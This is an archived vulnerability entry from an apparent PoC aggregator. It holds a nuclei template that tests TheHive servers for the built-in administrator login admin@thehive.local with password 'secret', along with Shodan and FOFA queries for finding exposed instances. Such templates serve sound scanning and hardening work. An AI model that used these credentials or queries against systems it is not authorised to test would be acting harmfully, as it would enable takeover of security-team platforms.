---
title: 'thehive-default-login: TheHive - Default Login'
cve: ''
severity: 高危
type: ''
vendor: strangebee
product: thehive
published: '2026-12-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/thehive/thehive-default-login.yaml
biupoc_url: https://poc.biu.life/ti/D8dhUZ1Sk3lmeAoHZlhVm-W-lDfWxL3K7ncIx1XVmk2VHJHLhxisN2Iv2FURhF6OZlE6JvMqyTZHmuWfQY0
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/thehive/thehive-default-login.yaml
---

# thehive-default-login: TheHive - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/D8dhUZ1Sk3lmeAoHZlhVm-W-lDfWxL3K7ncIx1XVmk2VHJHLhxisN2Iv2FURhF6OZlE6JvMqyTZHmuWfQY0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：thehive
- **收录日期**：2026-12-08
- **PoC 状态**：Public

## 描述

TheHive contains a default login caused by the platform creating the administrator account admin@thehive.local with the password secret on first start and only advising a change, letting remote attackers sign in with the admin profile and manage organisations, users, API keys and platform configuration.

## PoC

```yaml
id: thehive-default-login

info:
  name: TheHive - Default Login
  author: s4e-io
  severity: high
  description: |
    TheHive contains a default login caused by the platform creating the administrator account admin@thehive.local with the password secret on first start and only advising a change, letting remote attackers sign in with the admin profile and manage organisations, users, API keys and platform configuration.
  reference:
    - https://docs.strangebee.com/thehive/administration/perform-initial-setup-as-admin/
    - https://hub.docker.com/r/strangebee/thehive
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:strangebee:thehive:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: strangebee
    product: thehive
    shodan-query:
      - http.favicon.hash:-1522447915
      - http.title:"TheHive"
    fofa-query:
      - icon_hash="-1522447915"
      - title="TheHive"
  tags: thehive,strangebee,default-login

variables:
  username: "admin@thehive.local"
  password: "secret"

http:
  - raw:
      - |
        POST /api/v1/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"user":"{{username}}","password":"{{password}}"}

    host-redirects: true
    max-redirects: 2

    matchers:
      - type: dsl
        dsl:
          - 'regex("\"login\"\\s*:\\s*\"admin@thehive\\.local\"", body)'
          - 'contains_all(body, "\"managePlatform\"", "\"organisation\"")'
          - 'contains(to_lower(header), "thehive-session=")'
          - 'contains(content_type, "json")'
          - 'status_code == 200'
        condition: and
# digest: 4b0a00483046022100b3b5caac21af42bba8be4fa734fe6c552604c0885533dca627b9de8fe423b239022100f5ab77718276beac3fdb6500da8d35c552cbede0faa8e2af77ca2efd1d01ebc0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_thehive-default-login-thehive-default-login.yaml`](../../pocs/2026/2026_thehive-default-login-thehive-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/thehive/thehive-default-login.yaml
